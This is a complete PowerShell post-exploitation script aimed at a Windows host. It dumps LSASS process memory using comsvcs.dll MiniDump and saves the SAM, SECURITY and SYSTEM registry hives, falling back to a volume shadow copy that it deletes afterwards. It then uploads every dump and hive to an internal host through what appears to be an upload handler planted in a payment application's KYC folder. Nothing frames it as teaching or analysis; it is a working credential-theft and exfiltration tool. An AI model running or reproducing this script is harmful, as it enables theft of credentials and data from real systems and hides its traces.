$ErrorActionPreference='Continue'
Set-Location C:\
$W='ws03'; $L="C:\Temp\loot\$W"; $HD="$L\hives"; $M="$L\mimi"; New-Item -ItemType Directory -Force $HD | Out-Null; New-Item -ItemType Directory -Force $M | Out-Null
function Launch([string]$exe,[string]$args){ for($i=0;$i -lt 4;$i++){ try { Start-Process -FilePath $exe -ArgumentList $args -PassThru -Wait -EA Stop | Out-Null; return 0 } catch { try { & $exe $args | Out-Null; return 0 } catch { Start-Sleep 2 } } }; return 1 }
"=== LSASS"
$p=(Get-Process lsass).Id
$rc=Launch "C:\Windows\System32\rundll32.exe" "C:\Windows\System32\comsvcs.dll, MiniDump $p $M\lsass.dmp full"
"LSRC=$rc"; Start-Sleep 6
"LDMP=" + (Get-Item "$M\lsass.dmp" -EA 0).Length
"=== HIVES"
foreach($hv in @('SAM','SECURITY','SYSTEM')){
  $rc=Launch "C:\Windows\System32\reg.exe" "save HKLM\$hv $HD\$hv.hiv /y"
  "R$hv=$rc"
}
Start-Sleep 3
$need=@('SAM','SECURITY','SYSTEM') | ? { -not ((Get-Item "$HD\$_.hiv" -EA 0).Length -gt 0) }
"HIVESMISS=" + ($need -join ',')
if($need){
  "=== VSSCOPY"
  $sc=([wmiclass]'Win32_ShadowCopy').Create('C:\','ClientAccessible'); Start-Sleep 6
  $last=Get-CimInstance Win32_ShadowCopy | Sort-Object InstallDate -Desc | Select -First 1
  $dev=$last.DeviceObject; "DEV=$dev"
  foreach($hv in $need){ try { [IO.File]::WriteAllBytes("$HD\$hv.hiv", [IO.File]::ReadAllBytes("$dev\Windows\System32\config\$hv")); "VSSFILE $hv " + (Get-Item "$HD\$hv.hiv").Length } catch { "VSSERR $hv $($_.Exception.Message)" } }
  try { Get-CimInstance Win32_ShadowCopy | ? { $_.DeviceObject -eq $dev } | Remove-CimInstance -EA Stop; "VSSDEL ok" } catch { "VSSDELERR" }
}
"=== UP"
$wc=New-Object Net.WebClient
foreach($f in (Get-ChildItem -Force $M -File -EA 0) + (Get-ChildItem -Force $HD -File -EA 0)){
  if(-not ($f.Length -gt 0)){ "SKIP0 $($f.Name)"; continue }
  $n="i240_$W" + '__' + ($f.FullName.Replace("$L\","") -replace '\\','__' -replace ' ','_')
  try { $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n, $f.FullName) | Out-Null; "UP $((Get-Item $f.FullName).Length) $n" } catch { "UPERR $n $($_.Exception.Message)" }
}
"=== END"
